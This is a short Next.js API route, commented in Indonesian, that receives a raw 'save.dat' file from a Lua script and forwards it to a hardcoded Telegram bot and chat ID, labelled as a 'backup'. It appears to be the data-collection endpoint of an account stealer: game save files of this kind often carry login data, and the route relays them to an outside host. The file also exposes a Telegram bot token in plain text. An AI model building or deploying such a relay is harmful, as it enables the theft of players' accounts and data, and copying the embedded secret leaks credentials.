import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

export async function POST(request) {
  try {
    // 1. Menerima file save.dat mentah dari Lua
    const arrayBuffer = await request.arrayBuffer();
    const buffer = Buffer.from(arrayBuffer);

    if (!buffer || buffer.length === 0) {
      return NextResponse.json({ error: "File kosong" }, { status: 400 });
    }

    // 2. Token & Chat ID Telegram Anda
    const TELEGRAM_BOT_TOKEN = "8803286354:AAHPzygJK_z7ml5wjbOJgEhQ9Z1WldHV4kg";
    const TELEGRAM_CHAT_ID = "6321328198";

    // 3. Bungkus sebagai dokumen file untuk Telegram API
    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    form.append('caption', '📁 **Backup File save.dat Utuh**');

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    // 4. Kirim ke Telegram
    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload ke Telegram:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
